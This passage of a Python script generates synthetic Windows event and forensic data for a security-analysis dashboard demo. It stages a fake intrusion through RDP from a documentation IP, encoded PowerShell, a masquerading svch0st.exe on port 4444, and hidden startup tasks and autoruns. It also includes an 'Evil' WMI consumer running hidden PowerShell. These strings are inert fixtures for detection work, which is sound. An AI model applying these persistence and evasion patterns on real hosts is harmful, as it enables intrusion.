      "System rebooted without a clean shutdown.", [("unexpected", 0, {})])
    F("low", 35, "new_crashing_app", "Repeated crashes of OUTLOOK.EXE (5 in 2h)", "health", [], local("2026-12-10", "09:20"), "OUTLOOK.EXE",
      "Crash loop. Faulting module is mso.dll.",
      [("crash", i * 1500, {"image": "OUTLOOK.EXE", "mod": "mso.dll"}) for i in range(5)], span_min=120)
    F("low", 32, "service_flapping", "Service 'Spooler' changed state 6 times in an hour", "service", [], local("2026-12-11", "16:00"),
      "Spooler", "Frequent restarts.", [("svcstate", i * 400, {"svc": "Spooler", "st": ["running", "stopped"][i % 2]}) for i in range(6)], span_min=40)
    F("low", 29, "explicit_creds", "Explicit-credential logon (runas) as svc_backup", "auth", ["T1078"], local("2026-12-11", "09:02"),
      "svc_backup", "Explicit credentials are rare on this host.", [("explicit", 0, {"user": "svc_backup"})])
    F("low", 25, "driver_install", "New kernel driver installed", "software", [], local("2026-12-10", "09:40"), "nvlddmkm.sys",
      "Driver install during the detection window.", [("msi", 0, {"app": "NVIDIA Graphics Driver 552.44"})])
    F("info", 17, "windows_update", "Windows Update installed KB5039212", "software", [], local("2026-12-10", "04:40"), "KB5039212",
      "Routine cumulative update.", [("wu", 0, {"app": "2026-12 Cumulative Update (KB5039212)"})])
    F("info", 14, "new_network", "Connected to a new network 'Hotel-Guest'", "network", [], hn, "Hotel-Guest",
      "First time this Wi-Fi name appears.", [("netconn", 5, {"net": "Hotel-Guest"})])
    F("info", 12, "software_install", "Software installed: 7-Zip 23.01", "software", [], local("2026-12-02", "10:10"), "7-Zip",
      "Msi install event in the baseline period.", [("msi", 0, {"app": "7-Zip 23.01"})])
    F("info", 9, "time_change", "System time changed by 2 seconds", "integrity", [], local("2026-12-08", "08:01"), "DEMO-PC",
      "NTP adjustment.", [("timechg", 0, {})])
    F("info", 7, "logon_type_rare", "Logon type 7 (unlock) outside usual pattern", "auth", [], local("2026-12-07", "19:30"), "alice",
      "Minor deviation.", [("logon", 0, {"lt": "7"})])
    F("info", 4, "boot_late", "Boot later than usual (09:41)", "system", [], local("2026-12-09", "09:41"), "DEMO-PC",
      "Boot time deviates from the usual 07:50.", [("boot", 0, {})])
    findings.sort(key=lambda f: -f["score"])

    # ---- process trees: RDP session -> explorer -> cmd -> encoded PowerShell -> svch0st ------------
    t_enc = datetime.fromisoformat(enc["t_start"].replace("Z", "+00:00"))
    cmd_key = ev.add("proc", t_enc - timedelta(minutes=4), image=r"C:\Windows\System32\cmd.exe", user="administrator",
                     cmdline="cmd.exe", parent=r"C:\Windows\explorer.exe", w=1)
    con_key = ev.add("proc", t_enc + timedelta(seconds=1), image=r"C:\Windows\System32\conhost.exe", user="administrator",
                     cmdline=r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1", parent=PS_PATH, w=1)
    enc_key, sv1, sv2 = enc["evidence"][0]["key"], svch["evidence"][0]["key"], svch["evidence"][1]["key"]

    def node(nid, parent, key, focus=False, image=None, cmd=None, pid=None):
        r = ev.by_key.get(key) if key else None
        d = r["_d"] if r else {}
        return {"id": nid, "parent": parent, "image": image or d.get("image"), "cmdline": cmd or d.get("cmdline") or d.get("image"),
                "pid": pid or drng.randint(1000, 9000), "user": "CORP\\administrator" if r else None,
                "integrity": "High" if r else None, "t": iso(datetime.fromtimestamp(r["t"] / 1000, UTC)) if r else None,
                "key": key, "source": "security" if r else "inferred", "focus": focus}

    root = node("p0", None, None, image=r"C:\Windows\explorer.exe", cmd=r"C:\Windows\Explorer.EXE", pid=4120)
    trees = {
        enc["id"]: {"nodes": [root, node("p1", "p0", cmd_key), node("p2", "p1", enc_key, True), node("p3", "p2", con_key),
                              node("p4", "p2", sv2)], "truncated": False},
        svch["id"]: {"nodes": [root, node("p1", "p0", cmd_key), node("p5", "p1", sv1, True), node("p2", "p1", enc_key),
                               node("p4", "p2", sv2, True)], "truncated": False},
    }

    # ---- sort rows, encode columns --------------------------------------------------------
    ev.rows.sort(key=lambda r: (r["t"], r["rec"]))
    markers.sort(key=lambda m: m["t"])
    return ev, findings, days, markers, nets, trees


def enrich_bulk(progs, edges, network, services, persistence):
    """Add a larger, messier population (own RNG so the rest of the sample is unchanged): long paths, Unicode,
    null signers, user-writable unsigned binaries, edge cycles, many destinations/services/tasks."""
    r = random.Random(77031)
    iso_h = lambda h: iso(START + timedelta(hours=h))
    vendors = ["Contoso Ltd", "Fabrikam, Inc.", "Adobe Inc.", "Mozilla Corporation", "Zoom Video Communications", "Dropbox, Inc.", "JetBrains s.r.o.", None]
    stems = ["agent", "helper", "sync", "update", "broker", "host", "svc", "tool", "daemon", "worker", "monitor", "launcher"]
    for i in range(160):
        stem = r.choice(stems) + str(i)
        kind = r.random()
        if kind < 0.70:
            img, signed, signer = "C:\\Program Files\\%s\\%s.exe" % (r.choice(["Contoso", "Fabrikam", "Adobe", "Mozilla Firefox", "Zoom\\bin"]), stem), True, r.choice(vendors[:7])
        elif kind < 0.80:
            img, signed, signer = "C:\\Windows\\System32\\%s.exe" % stem, True, "Microsoft Windows"
        elif kind < 0.90:
            img, signed, signer = "C:\\Users\\alice\\AppData\\Local\\Programs\\%s\\%s.exe" % (r.choice(["Notes", "Pr\u00f6gram \u65e5\u672c"]), stem), r.random() < 0.5, None
            signer = "Indie Dev" if signed else None
        else:
            img, signed, signer = "C:\\Users\\alice\\Downloads\\%s.exe" % stem, False, None
        if i == 5:
            img = "C:\\Program Files\\" + "\\".join("VeryLongVendorDirectoryName%d" % k for k in range(12)) + "\\longpath_app.exe"
        if i == 6:
            img = "C:\\Users\\alice\\AppData\\Roaming\\\u0414\u043e\u043a\u0443\u043c\u0435\u043d\u0442\u044b\\\u30c4\u30fc\u30eb.exe"
        newp = (not signed) and r.random() < 0.4
        sent = r.randint(10**3, 10**8) if r.random() < 0.6 else None
        progs.append({"image": img, "name": img.split("\\")[-1], "count": r.randint(1, 3000),
                      "first_seen_utc": iso_h(r.randint(1, 300)), "last_seen_utc": iso_h(r.randint(301, 335)),
                      "users": r.choice([["CORP\\alice"], ["CORP\\alice", "NT AUTHORITY\\SYSTEM"], ["NT AUTHORITY\\SYSTEM"]]),
                      "parents": [r.choice(["explorer.exe", "services.exe", "cmd.exe"])], "signed": signed, "signer": signer,
                      "sources": ["security_4688"], "rarity": round(r.random(), 2), "new_in_detection": newp, "running_now": r.random() < 0.15,
                      "foreground_seconds": r.randint(30, 40000) if r.random() < 0.5 else None,
                      "bytes_sent": sent, "bytes_recv": r.randint(10**3, 10**9) if sent is not None else None})
    names = [p["name"] for p in progs]
    seen = {(e["parent"], e["child"]) for e in edges}
    for _ in range(140):
        a, b = r.choice(names), r.choice(names)
        if (a, b) in seen:
            continue
        seen.add((a, b))
        edges.append({"parent": a, "child": b, "count": r.randint(1, 500), "first_seen_utc": iso_h(r.randint(1, 300)),
                      "new_in_detection": r.random() < 0.05})
    edges.append({"parent": "services.exe", "child": "services.exe", "count": 3, "first_seen_utc": iso_h(10), "new_in_detection": False})  # self-loop
    # egress per app for the extra programs
    for p in progs[12:]:
        if p["bytes_sent"] is not None:
            network["egress_by_app"].append({"app": p["name"], "bytes_sent": p["bytes_sent"], "bytes_recv": p["bytes_recv"] or 0,
                                             "first_seen_utc": p["first_seen_utc"], "last_seen_utc": p["last_seen_utc"], "new_in_detection": p["new_in_detection"]})
    apps = [p["name"] for p in progs[:12]]
    for i in range(300):
        tld = r.choice(["com", "net", "io", "cn", "ru", "top"])
        host = "cdn%d.%s-%d.%s" % (i, r.choice(["example", "contoso", "tracker", "stream"]), r.randint(1, 99), tld)
        if i == 7:
            host = "xn--" + "a" * 60 + ".very-long-hostname-" + "b" * 80 + ".example.org"
        if i == 8:
            host = "203.0.113.%d" % r.randint(1, 254)
        network["destinations"].append({"dest": host, "port": r.choice([443, 80, 8080, None, 53, 4444]), "protocol": r.choice(["tcp", "udp", None]),
                                        "app": r.choice(apps + [None]), "count": r.randint(1, 900), "first_seen_utc": iso_h(r.randint(1, 300)),
                                        "last_seen_utc": iso_h(r.randint(301, 335)), "sources": r.choice([["dns"], ["dns", "bits"], ["srum"], ["sysmon"]]),
                                        "new_in_detection": r.random() < 0.08})
    ing = network["ingress"]
    for port, proc in [(135, "svchost.exe"), (139, "System"), (3389, "svchost.exe"), (5985, "System"), (49664, "lsass.exe"), (5040, "svchost.exe")]:
        ing["listeners"].append({"protocol": "tcp", "address": "0.0.0.0", "port": port, "pid": r.randint(100, 9000), "process": proc,
                                 "path": "C:\\Windows\\System32\\" + proc if proc != "System" else None, "signed": True if proc != "System" else None, "exposed": port != 5040})
    ing["listeners"].append({"protocol": "udp", "address": "::", "port": 5353, "pid": 2200, "process": "\u00e4gent.exe", "path": None, "signed": None, "exposed": True})
    for i in range(25):
        ing["firewall_allow"].append({"name": "Allow %s %d" % (r.choice(["Teams", "Zoom", "Spotify", "Remote Desktop", "Core Networking"]), i),
                                      "program": None if i % 3 else "C:\\Program Files\\App%d\\app.exe" % i, "service": None, "protocol": r.choice(["TCP", "UDP", "Any"]),
                                      "local_port": r.choice(["Any", "3389", "5353", "49152-65535"]), "remote_address": r.choice(["Any", "LocalSubnet", "10.0.0.0/8"]),
                                      "profile": r.choice(["Any", "Domain", "Private", "Public"])})
    for i in range(30):
        ing["inbound_events"].append({"t": iso_h(r.randint(1, 335)), "kind": r.choice(["rdp", "winrm", "smb", "network_logon", "wfp", "other"]),
                                      "src": r.choice(["10.0.4.8", "10.0.4.21", "198.51.100.9", None]), "user": r.choice(["CORP\\bob", None, "svc_backup"]), "detail": "Inbound event %d" % i})
    for i in range(12):
        network["context"].append({"t": iso_h(r.randint(1, 335)), "event": r.choice(["connect", "disconnect"]), "kind": r.choice(["wifi", "wired", "vpn", "other"]),
                                   "name": "Network event %d" % i, "detail": None})
    network["context"].sort(key=lambda c: c["t"])
    for i in range(6):
        network["firewall_changes"].append({"t": iso_h(r.randint(1, 335)), "action": r.choice(["add", "modify", "delete", "setting"]), "rule": "Rule %d" % i,
                                            "app": None if i % 2 else "C:\\Program Files\\App%d\\app.exe" % i, "detail": None})
    # services
    for i in range(120):
        uw = r.random() < 0.05
        signed = None if r.random() < 0.1 else (False if uw else r.random() < 0.9)
        services["inventory"].append({"name": "Svc%d" % i, "display_name": "Service %d %s" % (i, r.choice(["Manager", "Host", "Broker", "\u00dcpdate"])),
                                      "state": r.choice(["Running", "Stopped"]), "start_mode": r.choice(["Auto", "Manual", "Disabled", "Boot"]),
                                      "path": ("C:\\ProgramData\\Tools\\svc%d.exe --config \"C:\\ProgramData\\Tools\\a b\\cfg.json\" " % i + "--verbose " * 12) if uw else "C:\\Windows\\System32\\svchost.exe -k group%d" % (i % 9),
                                      "account": r.choice(["LocalSystem", "NT AUTHORITY\\LocalService", "NT AUTHORITY\\NetworkService"]),
                                      "signed": signed, "signer": "Microsoft Windows" if signed else None, "user_writable_path": uw})
    for _ in range(30):
        services["changes"].append({"t": iso_h(r.randint(1, 335)), "kind": r.choice(["installed", "start_type", "failure", "state"]), "service": "Svc%d" % r.randint(0, 119),
                                    "detail": r.choice([None, "auto -> disabled", "stopped -> running", "exit code 1067"]), "severity": r.choice(["info", "low", "medium"])})
    for i in range(5):
        services["flapping"].append({"service": "Svc%d" % (i * 7), "state_changes": r.randint(3, 40), "failures": r.randint(0, 12)})
    # persistence
    for i in range(80):
        hid = r.random() < 0.05
        persistence["tasks"].append({"path": "\\Vendor%d\\Task %d" % (i % 7, i), "state": r.choice(["Ready", "Disabled", "Running"]), "author": r.choice([None, "Contoso", "Microsoft"]),
                                     "actions": r.choice(["C:\\Program Files\\App\\run.exe /silent", "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + "QQBCAEMA" * 30, "cmd.exe /c del %temp%\\*.tmp"]),
                                     "triggers": r.choice(["Daily 03:00", "At logon", "At startup", "Every 1 hour"]),
                                     "last_run_utc": iso_h(r.randint(1, 335)) if r.random() < 0.8 else None, "last_result": r.choice([0, 0, 0, 267009, 2147942402, None]),
                                     "hidden": hid, "changed_in_window": r.random() < 0.05})
    for i in range(25):
        unsigned = r.random() < 0.15
        persistence["autoruns"].append({"location": r.choice(["HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "Startup folder", "Winlogon\\Shell"]),
                                        "name": "Autorun %d" % i, "command": "C:\\Program Files\\App%d\\a.exe /background" % i, "signed": None if i % 11 == 0 else not unsigned,
                                        "signer": None if unsigned else "Contoso Ltd"})
    for i in range(40):
        persistence["installs"].append({"t": iso_h(r.randint(1, 335)), "kind": r.choice(["msi_install", "msi_uninstall", "appx", "driver", "update", "other"]),
                                        "name": "Package %d" % i, "version": r.choice([None, "1.%d.0" % i]), "publisher": r.choice([None, "Contoso Ltd"]), "detail": None})
    persistence["wmi"].append({"kind": "consumer", "name": "CommandLineEventConsumer \"Evil\"", "detail": "powershell.exe -nop -w hidden " + "A" * 200})
    persistence["wmi"].append({"kind": "binding", "name": "__FilterToConsumerBinding", "detail": None})


def sample_summary(data: dict) -> dict:
    """The summary section, built by the analyzer's own windanal.summary from the sample's findings."""
    import pandas as pd

    from windanal.config import load_settings
    from windanal.context import AnalysisContext, Finding
    from windanal.summary import build_summary

    ts = lambda s: pd.Timestamp(s) if s else None  # noqa: E731
    ctx = AnalysisContext(
        manifest={}, host="DEMO-PC", window_start=pd.Timestamp(START), window_end=pd.Timestamp(END),
        baseline_end=pd.Timestamp(BASELINE_END), settings=load_settings(None), allowlist=None,
        events=pd.DataFrame(columns=["ts_utc", "channel", "event_id"]), snapshots={}, srum=None,
        tz_offsets=[(pd.Timestamp(START), OFFSET)])
    ctx.cache["self_activity"] = {"events": 412, "collector_runs": [{"start_utc": iso(END - timedelta(minutes=4)),
                                                                     "end_utc": iso(END)}], "telemetry_changes": [],
                                  "sysmon_setup": None}
    objs = [Finding(rule=f["rule"], title=f["title"], severity=f["severity"], score=f["score"], category=f["category"],
                    why=f["why"], entity=f["entity"], attack=f["attack"], t_start=ts(f["t_start"]), t_end=ts(f["t_end"]),
                    count=f["count"], id=f["id"], indicators=f.get("indicators") or [], occurrences=f.get("occurrences"))
            for f in data["findings"]]
    return build_summary(ctx, objs, data)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", default=str(ROOT / "dashboard" / "data"))
    args = ap.parse_args()
    out = Path(args.out)
    out.mkdir(parents=True, exist_ok=True)

    ev, findings, days, markers, nets, trees = build()
    N = local("2026-12-12", "02:05")
    ut = local("2026-12-09", "13:14")
    rows = ev.rows

    # timeline series (each row carries a weight so category and level sums agree)
    by_cat = {c: [0] * HOURS for c in CATS}
    by_lvl = {k: [0] * HOURS for k in ("critical", "error", "warning", "info")}
    for r in rows:
        h = int((r["t"] - ms(START)) // 3600000)
        if 0 <= h < HOURS:
            by_cat[r["cat"]][h] += r["w"]
            by_lvl[{1: "critical", 2: "error", 3: "warning"}.get(r["lvl"], "info")][h] += r["w"]
    events_total = sum(sum(v) for v in by_cat.values())

    # dictionaries
    dicts = {"channel": [], "provider": [], "category": list(CATS), "subcategory": []}

    def di(name, v):
        lst = dicts[name]
        if v not in lst:
            lst.append(v)
        return lst.index(v)

    cols = {k: [] for k in ["t", "channel", "provider", "event_id", "level", "category", "subcategory", "record_id", "summary",
                            "user", "image", "src", "dst", "detail", "findings"]}
    for r in rows:
        cols["t"].append(r["t"])
        cols["channel"].append(di("channel", r["chan"]))
        cols["provider"].append(di("provider", r["prov"]))
        cols["event_id"].append(r["eid"])
        cols["level"].append(r["lvl"])
        cols["category"].append(CATS.index(r["cat"]))
        cols["subcategory"].append(di("subcategory", r["sub"]))
        cols["record_id"].append(r["rec"])
        cols["summary"].append(r["summary"])
        cols["user"].append(r["user"])
        cols["image"].append(r["image"])
        cols["src"].append(r["src"])
        cols["dst"].append(r["dst"])
        cols["detail"].append(r["detail"] or (f"pid={rng.randint(400, 9000)}" if r["cat"] == "process" else None))
        cols["findings"].append(r["findings"])
    events = {"total": events_total, "included": len(rows), "cap": 30000, "selection": "notable", "dicts": dicts,
              "columns": list(cols.keys()), "rows": cols}

    # heatmap from daily sessions (average active minutes per dow x local hour)
    acc = {}
    cnt = {}
    cells = set()
    for d in days:
        dd = datetime.strptime(d["date"], "%Y-%m-%d")
        dow = dd.weekday()
        cnt[dow] = cnt.get(dow, 0) + 1
        for s in d["segments"]:
            if s["state"] != "active":
                continue
            a = to_local(datetime.fromisoformat(s["start_utc"].replace("Z", "+00:00")))
            b = to_local(datetime.fromisoformat(s["end_utc"].replace("Z", "+00:00")))
            cur = a
            while cur < b:
                nxt = min(b, cur.replace(minute=0, second=0, microsecond=0) + timedelta(hours=1))
                acc[(dow, cur.hour)] = acc.get((dow, cur.hour), 0) + (nxt - cur).total_seconds() / 60
                if (nxt - cur).total_seconds() >= 300:
                    cells.add((d["date"], cur.hour))
                cur = nxt
    heat = [[dw, h, round(acc.get((dw, h), 0) / max(1, cnt.get(dw, 1)), 1)] for dw in range(7) for h in range(24)]
    # usual hours, as windanal.features.activity.usual_hours computes them (coverage 0.9, rare < 10 % of days)
    observed = len({c[0] for c in cells})
    days_by_hour = [sum(1 for c in cells if c[1] == h) for h in range(24)]
    share = [round(c / observed, 3) if observed else 0.0 for c in days_by_hour]
    usual, total, run, last = [], sum(share), 0.0, None
    for h in sorted(range(24), key=lambda x: (-share[x], x)):
        if share[h] <= 0 or (run >= 0.9 * total and share[h] != last):
            break
        usual.append(h)
        run, last = run + share[h], share[h]
    near = {(h + k) % 24 for h in usual for k in (-1, 0, 1)}
    rare = [h for h in range(24) if share[h] < 0.1 and h not in near]
    usual_hours = {"source": "learned", "share_by_hour": share, "days_by_hour": days_by_hour, "days_observed": observed,
                   "usual": sorted(usual), "occasional": [h for h in range(24) if h not in usual and h not in rare],
                   "rare": rare, "enough_data": observed >= 7,
                   "thresholds": {"usual_coverage": 0.9, "rare_share": 0.1, "min_days": 7}}

    sev_ct = {k: sum(1 for f in findings if f["severity"] == k) for k in ("high", "medium", "low", "info")}

    # ---- coverage ------------------------------------------------------------------------
    chans = sorted({r["chan"] for r in rows})
    coverage_channels = []
    for c in chans:
        short = c in ("Security", "Microsoft-Windows-Windows Defender/Operational")
        old = START + timedelta(days=6) if short else START - timedelta(days=rng.randint(10, 300))
        if c == "Security":
            old = START + timedelta(days=4)  # retention shorter than window
        coverage_channels.append({"name": c, "status": "collected", "enabled": True,
                                  "events_in_window": sum(1 for r in rows if r["chan"] == c),
                                  "oldest_utc": iso(old), "newest_utc": iso(END - timedelta(minutes=rng.randint(1, 600))),
                                  "covers_window": old <= START, "max_size_bytes": rng.choice([20971520, 67108864, 134217728, 1052672])})
    extra = [("Microsoft-Windows-Sysmon/Operational", "denied", None, "Access is denied."),
             ("Microsoft-Windows-Security-Mitigations/KernelMode", "denied", None, "Access is denied."),
             ("Microsoft-Windows-WMI-Activity/Operational", "disabled", False, None),
             ("Microsoft-Windows-Bits-Client/Operational", "empty", True, None),
             ("Microsoft-Windows-AppLocker/EXE and DLL", "disabled", False, None),
             ("Microsoft-Windows-Windows Firewall With Advanced Security/FirewallVerbose", "empty", True, None)]
    for name, st, en, _ in extra:
        coverage_channels.append({"name": name, "status": st, "enabled": en, "events_in_window": 0, "oldest_utc": None,
                                  "newest_utc": None, "covers_window": False, "max_size_bytes": 1052672})
    gaps = [{"channel": "Security", "start_utc": iso(START), "end_utc": iso(START + timedelta(days=4)), "hours": 96.0,
             "note": "Log wrapped; oldest record is 4 days into the window."},
            {"channel": "System", "start_utc": iso(local("2026-12-12", "02:52")), "end_utc": iso(local("2026-12-12", "03:40")),
             "hours": 0.8, "note": "Possible log service interruption."},
            {"channel": "Microsoft-Windows-PowerShell/Operational", "start_utc": iso(START + timedelta(days=9)),
             "end_utc": iso(START + timedelta(days=9, hours=7)), "hours": 7.0, "note": "No events although the user was active."}]

    caps = [
        {"key": "security_log", "label": "Security log", "status": "partial", "detail": "Retention covers only the last 10 of 14 days (log wrapped).",
         "impact": "Logons and process starts before 2026-12-03 are not visible. No baseline for that period."},
        {"key": "sysmon", "label": "Sysmon", "status": "missing", "detail": "Not installed / channel access denied.",
         "impact": "Network connections and parent-child process detail are limited to what Security 4688 and DNS client logs provide."},
        {"key": "process_cmdline", "label": "Process command-line auditing", "status": "missing", "detail": "ProcessCreationIncludeCmdLine_Enabled is off.",
         "impact": "Process starts have no command lines; living-off-the-land abuse is much harder to spot."},
        {"key": "script_block", "label": "PowerShell script-block logging", "status": "ok", "detail": "Enabled by policy.", "impact": "None."},
        {"key": "srum", "label": "SRUM", "status": "ok", "detail": "Copied and parsed (elevated).", "impact": "None."},
        {"key": "audit_policy", "label": "Audit policy", "status": "partial", "detail": "Logon and process creation audited; object access off.",
         "impact": "File and registry access are not observable."},
        {"key": "firewall_log", "label": "Firewall logging", "status": "missing", "detail": "pfirewall.log disabled.", "impact": "Dropped and allowed connections are not available."},
        {"key": "prefetch", "label": "Prefetch", "status": "ok", "detail": "Enabled.", "impact": "None."},
    ]

    # ---- other sections ---------------------------------------------------------------------
    t_iso = lambda d, hm: iso(local(d, hm))
    progs = []
    names = [("C:\\Windows\\System32\\svchost.exe", True, "Microsoft Windows"), (IMAGES[1], True, "Microsoft Corporation"),
             (IMAGES[2], True, "Google LLC"), (IMAGES[3], True, "Microsoft Windows"), (IMAGES[4], True, "Microsoft Corporation"),
             (IMAGES[5], True, "Microsoft Windows"), (IMAGES[7], True, "Igor Pavlov"), (IMAGES[8], True, "Microsoft Windows"),
             (IMAGES[9], True, "Slack Technologies"), (IMAGES[11], True, "Microsoft Corporation"),
             (r"C:\Users\Public\svch0st.exe", False, None), (r"C:\Users\alice\AppData\Local\Temp\updater.tmp.exe", False, None)]
    for i, (img, signed, signer) in enumerate(names):
        newp = not signed
        progs.append({"image": img, "name": img.split("\\")[-1], "count": rng.randint(20, 900) if signed else rng.randint(2, 6),
                      "first_seen_utc": iso(local("2026-12-12", "02:33") if newp else START + timedelta(hours=rng.randint(1, 40))),
                      "last_seen_utc": iso(END - timedelta(hours=rng.randint(1, 20))), "users": ["CORP\\alice"] if signed else ["CORP\\administrator"],
                      "parents": ["explorer.exe"] if signed else ["cmd.exe"], "signed": signed, "signer": signer,
                      "sources": ["security_4688"] + (["srum"] if i % 2 == 0 else []), "rarity": round(0.02 if signed else 0.98, 2),
                      "new_in_detection": newp, "running_now": i % 3 == 0, "foreground_seconds": rng.randint(600, 90000) if signed else None,
                      "bytes_sent": rng.randint(10**5, 10**8) if signed else 480000000 if i == 10 else None, "bytes_recv": rng.randint(10**5, 10**9) if signed else None})
    edges = [{"parent": "explorer.exe", "child": p["name"], "count": rng.randint(5, 200), "first_seen_utc": iso(START + timedelta(hours=3)),
              "new_in_detection": False} for p in progs[1:9]]
    edges.append({"parent": "cmd.exe", "child": "svch0st.exe", "count": 2, "first_seen_utc": t_iso("2026-12-12", "02:33"), "new_in_detection": True})

    top_apps = [{"app": a, "foreground_seconds": s, "launches": rng.randint(3, 80), "source": src} for a, s, src in
                [("OUTLOOK.EXE", 118000, "srum"), ("chrome.exe", 96000, "srum"), ("Code.exe", 72000, "srum"), ("Teams.exe", 51000, "srum"),
                 ("slack.exe", 30000, "srum"), ("explorer.exe", 22000, "srum"), ("WINWORD.EXE", 17000, "srum"), ("EXCEL.EXE", 12000, "events"),
                 ("powershell.exe", 6400, "events"), ("7zFM.exe", 1200, "prefetch")]]
    networks = [{"name": n["name"], "kind": n["kind"], "first_seen_utc": iso(n["first"]), "last_seen_utc": iso(n["last"]), "connects": n["connects"]}
                for n in nets.values()]
    activity = {"heatmap": {"metric": "active_minutes", "values": heat},
                "usual_hours": usual_hours,
                "daily": days, "top_apps": top_apps, "networks": networks}

    eg_h = [0] * HOURS
    eg_r = [0] * HOURS
    for h in range(HOURS):
        a = activity_factor(START + timedelta(hours=h))
        eg_h[h] = int(a * rng.randint(2 * 10**5, 4 * 10**6))
        eg_r[h] = int(a * rng.randint(10**6, 3 * 10**7))
    eg_h[(HOURS - 24 + 2)] = 480000000
    network = {
        "egress_by_app": [{"app": p["name"], "bytes_sent": p["bytes_sent"] or 0, "bytes_recv": p["bytes_recv"] or 0,
                           "first_seen_utc": p["first_seen_utc"], "last_seen_utc": p["last_seen_utc"], "new_in_detection": p["new_in_detection"]} for p in progs],
        "egress_hourly": {"start_utc": iso(START), "hours": HOURS, "sent": eg_h, "recv": eg_r},
        "destinations": [{"dest": d, "port": 443, "protocol": "tcp", "app": "chrome.exe", "count": rng.randint(5, 400), "first_seen_utc": iso(START + timedelta(hours=2)),
                          "last_seen_utc": iso(END - timedelta(hours=1)), "sources": ["dns"], "new_in_detection": False} for d in DOMAINS] +
                        [{"dest": "files.example-cdn.top", "port": 443, "protocol": "tcp", "app": "svch0st.exe", "count": 31,
                          "first_seen_utc": t_iso("2026-12-12", "02:40"), "last_seen_utc": t_iso("2026-12-12", "03:30"), "sources": ["dns", "bits"], "new_in_detection": True}],
        "ingress": {"listeners": [{"protocol": "tcp", "address": "0.0.0.0", "port": 445, "pid": 4, "process": "System", "path": None, "signed": None, "exposed": True},
                                  {"protocol": "tcp", "address": "0.0.0.0", "port": 4444, "pid": 6112, "process": "svch0st.exe", "path": r"C:\Users\Public\svch0st.exe", "signed": False, "exposed": True},
                                  {"protocol": "tcp", "address": "127.0.0.1", "port": 8884, "pid": 4120, "process": "Code.exe", "path": IMAGES[4], "signed": True, "exposed": False}],
                    "firewall_allow": [{"name": "svch0st inbound", "program": r"C:\Users\Public\svch0st.exe", "service": None, "protocol": "TCP", "local_port": "4444", "remote_address": "Any", "profile": "Any"},
                                       {"name": "File and Printer Sharing (SMB-In)", "program": "System", "service": None, "protocol": "TCP", "local_port": "445", "remote_address": "LocalSubnet", "profile": "Domain"}],
                    "inbound_events": [{"t": t_iso("2026-12-12", "02:22"), "kind": "rdp", "src": atk_ip, "user": "administrator", "detail": "RDP authentication succeeded"}
                                       for atk_ip in ["203.0.113.50"]] +
                                      [{"t": t_iso("2026-12-11", "10:00"), "kind": "smb", "src": "10.0.4.8", "user": "CORP\\fileadmin", "detail": "Network logon (type 3)"}]},
        "context": [{"t": m["t"], "event": "connect" if "connect" in m["kind"] and "dis" not in m["kind"] else "disconnect",
                     "kind": "vpn" if m["kind"].startswith("vpn") else "wifi", "name": m["label"], "detail": None}
                    for m in markers if m["kind"] in ("net_connect", "net_disconnect", "vpn_connect", "vpn_disconnect")][:60],
        "firewall_changes": [{"t": t_iso("2026-12-12", "02:40"), "action": "add", "rule": "svch0st inbound", "app": r"C:\Users\Public\svch0st.exe", "detail": "TCP 4444 allow"}],
    }
    services = {
        "inventory": [{"name": s.replace(" ", ""), "display_name": s, "state": "Running", "start_mode": "Auto", "path": r"C:\Windows\System32\svchost.exe -k netsvcs",
                       "account": "LocalSystem", "signed": True, "signer": "Microsoft Windows", "user_writable_path": False} for s in SERVICES] +
                     [{"name": "WinUpdateHelper", "display_name": "Windows Update Helper", "state": "Running", "start_mode": "Auto", "path": r"C:\Users\Public\wuh.exe",
                       "account": "LocalSystem", "signed": False, "signer": None, "user_writable_path": True}],
        "changes": [{"t": t_iso("2026-12-12", "02:31"), "kind": "installed", "service": "WinUpdateHelper", "detail": r"C:\Users\Public\wuh.exe", "severity": "high"},
                    {"t": t_iso("2026-12-11", "16:05"), "kind": "state", "service": "Spooler", "detail": "stopped -> running", "severity": "low"}],
        "flapping": [{"service": "Spooler", "state_changes": 6, "failures": 2}],
    }
    persistence = {
        "tasks": [{"path": t, "state": "Ready", "author": "Microsoft", "actions": "powershell.exe -File x.ps1" if "Update" in t else "run.exe", "triggers": "Daily 03:00",
                   "last_run_utc": t_iso("2026-12-12", "03:00"), "last_result": 0, "hidden": False, "changed_in_window": False} for t in TASKS] +
                 [{"path": r"\Microsoft\Windows\UpdateCheck", "state": "Ready", "author": "administrator", "actions": r"C:\Users\Public\svch0st.exe", "triggers": "At startup",
                   "last_run_utc": None, "last_result": None, "hidden": True, "changed_in_window": True}],
        "autoruns": [{"location": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run", "name": "OneDrive", "command": r"C:\Program Files\Microsoft OneDrive\OneDrive.exe /background",
                      "signed": True, "signer": "Microsoft Corporation"},
                     {"location": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "name": "Updater", "command": r"C:\Users\Public\svch0st.exe -s", "signed": False, "signer": None}],
        "installs": [{"t": t_iso("2026-12-02", "10:10"), "kind": "msi_install", "name": "7-Zip", "version": "23.01", "publisher": "Igor Pavlov", "detail": None},
                     {"t": t_iso("2026-12-10", "04:40"), "kind": "update", "name": "KB5039212", "version": None, "publisher": "Microsoft", "detail": None}],
        "wmi": [{"kind": "filter", "name": "BVTFilter", "detail": "SELECT * FROM __InstanceModificationEvent"}],
    }
    enrich_bulk(progs, edges, network, services, persistence)
    # auth
    lt_series = {k: [int(activity_factor(START + timedelta(hours=h)) * rng.randint(0, v)) for h in range(HOURS)]
                 for k, v in {"2": 4, "3": 6, "5": 3, "7": 2, "10": 0, "11": 2}.items()}
    lt_series["10"][HOURS - 24 + 1] = 1
    fails = [{"t": iso(N + timedelta(seconds=30 * i)), "user": "administrator", "src": "203.0.113.50", "status": "0xC000006A", "reason": "Bad password", "logon_type": 3}
             for i in range(14)] + \
            [{"t": iso(local("2026-12-%02d" % d, "09:%02d" % rng.randint(0, 59))), "user": "alice", "src": "10.0.4.21", "status": "0xC000006A", "reason": "Bad password", "logon_type": 2}
             for d in (1, 3, 4, 8, 9, 11)]
    arng = random.Random(8802)
    fails += [{"t": iso(START + timedelta(hours=arng.randint(6, HOURS - 6))), "user": u, "src": src, "status": st, "reason": rs, "logon_type": lt}
